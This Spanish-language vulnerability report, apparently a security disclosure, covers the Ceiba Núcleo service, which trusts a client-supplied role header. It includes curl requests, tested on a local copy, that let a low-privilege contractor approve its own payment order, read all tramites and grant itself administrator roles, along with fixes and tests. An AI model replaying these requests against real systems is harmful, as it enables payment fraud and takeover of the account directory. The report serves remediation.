# Ceiba Núcleo 3.4.0 — El encabezado `X-Ceiba-Rol-Activo` no se contrasta contra los roles de la cuenta: cualquier usuario autenticado decide trámites, libera órdenes de pago y administra el directorio

## Resumen

Al construir el contexto de una actuación, `ceiba/acceso.py` (`contexto_de`) lee el encabezado HTTP `X-Ceiba-Rol-Activo` controlado por quien llama, lo normaliza contra el catálogo global de roles (`catalogo.normalizar`) y **lo asigna directamente como rol activo de la sesión sin comprobar si ese rol pertenece a `cuenta["roles"]` en el directorio de identidad (`cuentas.json`)**. A diferencia de las rutas de radicación, asignación y tesorería —que usan `exigir_rol_efectivo` contra `cuentas.json`—, las rutas críticas de decisión de trámites (`POST /api/v1/tramites/{radicado}/decision`), bandeja/detalle (`GET /api/v1/bandeja`, `GET /api/v1/tramites/{radicado}`) y administración del directorio (`POST /api/v1/cuentas/{usuario}/roles`) autorizan exclusivamente a partir de `contexto.rol`. En consecuencia, cualquier cuenta autenticada con rol mínimo `solicitante` —incluso un usuario externo de contratista como `portal.bruma`— puede enviar `X-Ceiba-Rol-Activo: revisor` para aprobar sus propios trámites en revisión y liberar órdenes de pago en `ordenes-pago.json`, leer los trámites de todo el grupo, o enviar `X-Ceiba-Rol-Activo: administrador` para otorgarse todos los roles en `cuentas.json` de forma persistente. Lo reproduje localmente: con el token del contratista `portal.bruma`, aprobé su propio trámite `TR-2026-0141` (`$86 400 000`), liberando la orden de pago `OP-2026-0002` y elevando el total de la relación de pagos del periodo `2026-12` de **$41 200 000** a **$127 600 000**.

## Archivo y línea (defecto)

**`ceiba/acceso.py` → `contexto_de`**, líneas 78–111 (normaliza el encabezado contra el catálogo, pero omite verificar si el rol está asignado a la cuenta en `roles`):

```python
# ceiba/acceso.py
78: def contexto_de(almacen, sesion: Sesion | None, rol_declarado: str | None = None) -> Contexto:
86:     sesion = exigir_sesion(sesion)
87:     cuenta = cuenta_vigente(almacen, sesion)
88:     roles = tuple(cuenta.get("roles") or ())
89:
90:     if rol_declarado:
91:         canonico = catalogo.normalizar(rol_declarado)
92:         if canonico is None:
93:             raise errores.ErrorServicio(
94:                 400, f"el rol activo «{rol_declarado}» no está en el catálogo de roles"
95:             )
96:         rol, origen = canonico, "propagado"
        #   ^ No comprueba `if canonico not in roles:` antes de aceptar el rol propagado
...
105:     return Contexto(
106:         usuario=sesion.usuario,
107:         nombre=cuenta.get("nombre") or sesion.usuario,
108:         roles_cuenta=roles,
109:         rol=rol,
110:         origen_rol=origen,
111:     )
```

Piezas que consumen ese `Contexto` sin contrastar contra `cuentas.json`:
- **`ceiba/app.py:42-44`** (`_contexto`) y **`ceiba/acceso.py:174-176`** (`encabezado_rol`): leen `HTTP_X_CEIBA_ROL_ACTIVO` de la petición HTTP y lo entregan a `contexto_de`.
- **`ceiba/acceso.py:139-171`** (`puede_decidir`, `puede_administrar`, `ve_bandeja_completa`, `puede_ver_tramite`, `exigir_rol_de_decision`, `exigir_administracion`): evalúan únicamente `contexto.rol` e ignoran `contexto.roles_cuenta`.
- **`ceiba/tramites.py:86-127`** (`decidir`): verifica que `tramite["estado"] == "en_revision"`, actualiza el trámite en `tramites.json` con `decidido_con_rol = contexto.rol` y `origen_rol = "propagado"`, y si `decision == "aprobado"` llama a `pagos.liberar(almacen, actualizado)` (`ceiba/pagos.py:15-33`), escribiendo una orden `programada` en `ordenes-pago.json`. Además no comprueba segregación entre `tramite["solicitante"]` y `contexto.usuario`.
- **`ceiba/cuentas.py:12-23`** (`asignar_roles`): reemplaza `cuenta["roles"]` en `cuentas.json` cuando `exigir_administracion(contexto)` pasa.

**Rutas afectadas:**
- `POST /api/v1/tramites/{radicado}/decision` (`ceiba/app.py:147-152`, `decidir_tramite`)
- `POST /api/v1/cuentas/{usuario}/roles` (`ceiba/app.py:169-174`, `administrar_roles`)
- `GET /api/v1/bandeja` (`ceiba/app.py:94-97`, `bandeja`) y `GET /api/v1/tramites/{radicado}` (`ceiba/app.py:100-106`, `detalle_tramite`)
- `GET /api/v1/quien-soy` (`ceiba/app.py:84-91`, `quien_soy`)

## Flujo vulnerable (dato controlado → operación final)

```
Actor: cualquier cuenta activa autenticada (ej. portal.bruma, rol en directorio: ["solicitante"])
  dato controlado: encabezado HTTP X-Ceiba-Rol-Activo: "revisor" (o "administrador")
  → app.aplicacion / _despachar
  → app.decidir_tramite (app.py:147) / app.administrar_roles (app.py:169) / app.bandeja (app.py:94)
      → app._contexto → acceso.contexto_de(almacen, sesion, rol_declarado)      (acceso.py:78-111)
          catalogo.normalizar("revisor") => "revisor" (solo valida catálogo)     (catalogo.py:42-46)
          OMITE verificar `canonico in roles` contra cuentas.json
          devuelve Contexto(usuario="portal.bruma", roles_cuenta=("solicitante",),
                            rol="revisor", origen_rol="propagado")
      → acceso.exigir_rol_de_decision(contexto) → puede_decidir(contexto)        (acceso.py:139-163)
          comprueba contexto.rol in ("revisor", "administrador") => True
  → tramites.decidir (tramites.py:86-127)
      escribe decision="aprobado", decidido_por="portal.bruma",
      decidido_con_rol="revisor", origen_rol="propagado" en tramites.json
      → pagos.liberar (pagos.py:15-33)
          escribe orden OP-2026-0002 (estado="programada", valor=86400000) en ordenes-pago.json
  (Alternativa con X-Ceiba-Rol-Activo: "administrador" en POST /api/v1/cuentas/portal.bruma/roles)
  → acceso.exigir_administracion(contexto) => True                               (acceso.py:166-171)
  → cuentas.asignar_roles → almacen.actualizar_roles                             (cuentas.py:12-23)
      persiste todos los roles en cuentas.json, habilitando también rutas de exigir_rol_efectivo
```

De acuerdo con `docs/politica-segregacion.md` §2, ninguna cuenta puede actuar con un rol no asignado en `cuentas.json`. Confiar ciegamente en `X-Ceiba-Rol-Activo` rompe la segregación de funciones (§3) y permite tanto la autoaprobación de pagos como la toma total del directorio de identidad.

## Pasos para reproducir (copia local)

1. Levantar una copia aislada del servicio en el puerto `18017` (desde `repo/ceiba-gestion/`):
   ```bash
   python3 ejecutar.py --puerto 18017 --datos /tmp/ceiba-r17-prueba
   ```
   Sesiones de demostración usadas: `demo-proveedor-bruma-3d97b6` (`portal.bruma`, solo `["solicitante"]`) y `demo-tesoreria-marta-7c1d40` (`marta.quinto`, `["tesoreria"]`).

2. Verificar identidad inicial de `portal.bruma` y línea base de pagos del periodo `2026-12`:
   ```bash
   curl -s http://127.0.0.1:18017/api/v1/quien-soy \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6'
   # HTTP 200 -> {"usuario": "portal.bruma", "roles_cuenta": ["solicitante"], "rol_activo": "solicitante", "origen_rol": "sesion", ...}

   curl -s "http://127.0.0.1:18017/api/v1/pagos/relacion?periodo=2026-12" \
     -H 'X-Sesion: demo-tesoreria-marta-7c1d40'
   # HTTP 200 -> 1 orden (OP-2026-0001, $41 200 000), "total": 41200000, "cuenta": 1
   ```

3. **Controles negativos** (comportamiento esperado cuando el rol no se suplanta, está fuera de catálogo o la ruta usa `exigir_rol_efectivo`):
   ```bash
   # A) Decidir sin X-Ceiba-Rol-Activo -> 403
   curl -s -X POST http://127.0.0.1:18017/api/v1/tramites/TR-2026-0141/decision \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' -H 'Content-Type: application/json' \
     -d '{"decision":"aprobado","sustento":"intento sin rol propagado"}'
   # HTTP 403 -> {"error": "la actuación con rol «solicitante» no tiene permiso para decidir trámites"}

   # B) Encabezado con rol inexistente en el catálogo -> 400
   curl -s http://127.0.0.1:18017/api/v1/bandeja \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' -H 'X-Ceiba-Rol-Activo: contralor'
   # HTTP 400 -> {"error": "el rol activo «contralor» no está en el catálogo de roles"}

   # C) Ruta protegida con exigir_rol_efectivo ignorando el encabezado -> 403
   curl -s "http://127.0.0.1:18017/api/v1/pagos/relacion?periodo=2026-12" \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' -H 'X-Ceiba-Rol-Activo: tesoreria'
   # HTTP 403 -> {"error": "la cuenta no tiene el rol «tesoreria» asignado en el directorio de identidad"}
   ```

4. **Reproducción — Autoaprobación de trámite propio y liberación de orden de pago (`revisor`):**
   ```bash
   curl -s -X POST http://127.0.0.1:18017/api/v1/tramites/TR-2026-0141/decision \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' \
     -H 'X-Ceiba-Rol-Activo: revisor' \
     -H 'Content-Type: application/json' \
     -d '{"decision":"aprobado","sustento":"acta verificada por contratista"}'
   # HTTP 200 ->
   # {
   #   "radicado": "TR-2026-0141",
   #   "estado": "aprobado",
   #   "decision": "aprobado",
   #   "decidido_por": "portal.bruma",
   #   "decidido_con_rol": "revisor",
   #   "origen_rol": "propagado",
   #   "sustento": "acta verificada por contratista",
   #   "orden_pago": "OP-2026-0002"
   # }
   ```
   Verificar la relación de pagos actualizada como tesorería:
   ```bash
   curl -s "http://127.0.0.1:18017/api/v1/pagos/relacion?periodo=2026-12" \
     -H 'X-Sesion: demo-tesoreria-marta-7c1d40'
   # HTTP 200 -> incluye OP-2026-0002 (TR-2026-0141, Bruma Ingeniería S.A.S., valor 86400000,
   #             liberada_por "portal.bruma", liberada_con_rol "revisor"); "total": 127600000, "cuenta": 2
   ```

5. **Reproducción adicional — Lectura global de bandeja y escalación persistente de roles (`administrador`):**
   ```bash
   # Bandeja completa con trámites de otras cuentas (TR-2026-0138 y TR-2026-0142 de ana.ribera)
   curl -s http://127.0.0.1:18017/api/v1/bandeja \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' -H 'X-Ceiba-Rol-Activo: revisor'
   # HTTP 200 -> devuelve los 3 trámites del archivo

   # Autoasignación persistente de todos los roles en cuentas.json
   curl -s -X POST http://127.0.0.1:18017/api/v1/cuentas/portal.bruma/roles \
     -H 'X-Sesion: demo-proveedor-bruma-3d97b6' \
     -H 'X-Ceiba-Rol-Activo: administrador' \
     -H 'Content-Type: application/json' \
     -d '{"roles":["solicitante","gestor","revisor","tesoreria","administrador"]}'
   # HTTP 200 -> {"usuario": "portal.bruma", "roles": ["solicitante", "gestor", "revisor", "tesoreria", "administrador"], "actualizado": true}
   ```
   (Al finalizar, detener el servidor local y eliminar `/tmp/ceiba-r17-prueba`).

## Condiciones de aprovechamiento

- **Se necesita:** un token `X-Sesion` válido perteneciente a una cuenta activa (`activo: true`) en `cuentas.json`, incluso con el rol de menor privilegio (`solicitante`, como el contratista `portal.bruma` o la analista `ana.ribera`). Para decidir un trámite concreto, es necesario conocer su `radicado` (que el propio solicitante recibe al radicar u obtiene en `GET /api/v1/bandeja`) y que el trámite se encuentre en estado `en_revision`.
- **No se necesita:** tener asignado el rol `revisor`, `gestor` ni `administrador` en el directorio de identidad; conocer la sesión de otro usuario; ni acceso al Portal de Gestión (basta enviar peticiones directas al núcleo con el encabezado `X-Ceiba-Rol-Activo`). Incluso la restricción de estado `en_revision` se supera escalando primero a `administrador` en `cuentas.json` para luego usar el rol `gestor` sobre `POST /api/v1/tramites/{radicado}/asignacion`.
- **Qué limita el efecto:**
  - La cuenta debe estar activa en `cuentas.json` (`cuenta_vigente` bloquea cuentas inactivas con `403`).
  - El valor de `X-Ceiba-Rol-Activo` debe pertenecer a `catalogo.ALIAS`.
  - Solo se deciden trámites cuyo estado actual sea `en_revision` (`tramites.py:92-97`) y los radicados nuevos están limitados por periodos en estado `abierto`, contratistas en estado `activo` y `VALOR_MAXIMO` (`5 000 000 000`).
  - La decisión queda auditada en `tramites.json` y `ordenes-pago.json` con `decidido_por = "portal.bruma"` y `origen_rol = "propagado"`.

## Impacto

Rompe por completo la política de segregación de funciones (`docs/politica-segregacion.md` §2 y §3), la integridad de las decisiones de contratación y el control financiero de pagos del grupo empresarial:

- **Autoaprobación y liberación fraudulenta de pagos:** el usuario externo del contratista *Bruma Ingeniería S.A.S.* (`portal.bruma`, rol legítimo `solicitante`) aprobó su propio trámite `TR-2026-0141` por **$86 400 000**, generando la orden de pago programada `OP-2026-0002` y elevando el monto programado del periodo `2026-12` de **$41 200 000** a **$127 600 000** (+209,7 %). Como además `decidido_con_rol` y `liberada_con_rol` registran `"revisor"`, la comprobación simple de rol en `ordenes-pago.json` aparente legitimidad hasta que auditoría cruce `liberada_por` contra `cuentas.json`.
- **Compromiso total del directorio de identidad:** enviando `X-Ceiba-Rol-Activo: administrador` contra `POST /api/v1/cuentas/{usuario}/roles`, cualquier usuario puede modificar los roles de su propia cuenta o de terceros en `cuentas.json`, adquiriendo de forma permanente permisos de `gestor`, `revisor`, `tesoreria` y `administrador` (lo que además permite radicar trámites nuevos, asignarlos a revisión y aprobarlos en cadena sin intervención interna).
- **Exposición de información de todo el grupo:** enviando `X-Ceiba-Rol-Activo: revisor` (o `gestor`/`tesoreria`/`administrador`) en `GET /api/v1/bandeja`, un contratista externo consulta trámites, valores y objetos contractuales de otras cuentas y contratistas (por ejemplo `TR-2026-0138` y `TR-2026-0142` de *Viveros La Palma S.A.S.*).

## Remediación sugerida (cierra la causa)

1. **Validar en `contexto_de` que el rol declarado esté realmente asignado a la cuenta en el directorio (`cuentas.json`):**
   En `ceiba/acceso.py`:
   ```python
   if rol_declarado:
       canonico = catalogo.normalizar(rol_declarado)
       if canonico is None:
           raise errores.ErrorServicio(
               400, f"el rol activo «{rol_declarado}» no está en el catálogo de roles"
           )
       if canonico not in roles:
           raise errores.ErrorServicio(
               403,
               f"la cuenta no tiene el rol «{canonico}» asignado en el directorio de identidad",
           )
       rol, origen = canonico, "propagado"
   ```
   Si el núcleo no confía en un encabezado sin firma del Portal, no debe aceptar ningún rol que no figure en `cuenta["roles"]`.

2. **Aplicar segregación de funciones explícita en `tramites.decidir` (`ceiba/tramites.py`) conforme a política §3:**
   Impedir que el mismo usuario que radicó el trámite pueda decidirlo, aun si en el futuro llegara a acumular roles:
   ```python
   if tramite.get("solicitante") == contexto.usuario:
       raise errores.ErrorServicio(
           403, "quien radicó el trámite no puede decidirlo (segregación de funciones)"
       )
   ```

3. **Autenticar o eliminar la propagación de rol entre servicios internos:**
   Si el Portal debe propagar el rol activo, hacerlo mediante un canal autenticado (mTLS o firma HMAC compartida exclusiva entre Portal y Núcleo) y siempre tras validar pertenencia en `cuenta["roles"]`.

**Criterio de verificación:**
- Con el token de `portal.bruma` (roles `["solicitante"]`), enviar `X-Ceiba-Rol-Activo: revisor` a `POST /api/v1/tramites/TR-2026-0141/decision`, `X-Ceiba-Rol-Activo: administrador` a `POST /api/v1/cuentas/portal.bruma/roles` y `X-Ceiba-Rol-Activo: revisor` a `GET /api/v1/bandeja` debe responder **HTTP 403** y no modificar `tramites.json`, `ordenes-pago.json` ni `cuentas.json`.
- Una cuenta con múltiples roles legítimos (como `jorge.mena`, `["solicitante", "gestor"]`) debe seguir pudiendo seleccionar cualquiera de sus roles asignados (`X-Ceiba-Rol-Activo: solicitante` → HTTP 200), mientras que un rol no asignado (`revisor` o `administrador`) debe devolver HTTP 403.
- Agregar pruebas unitarias en `pruebas/test_decision.py` que validen el rechazo `403` ante un `X-Ceiba-Rol-Activo` no asignado a la cuenta en las tres rutas afectadas (`/decision`, `/roles`, `/bandeja`) y la imposibilidad de autoaprobación del `solicitante`.

## Referencias (opcional)

- OWASP API Security Top 10 (2023) — API5: Broken Function Level Authorization / API3: Broken Object Property Level Authorization.
- CWE-863: Incorrect Authorization.
- CWE-269: Improper Privilege Management.
- CWE-290: Authentication Bypass by Spoofing (confianza en encabezado HTTP controlado por el cliente).
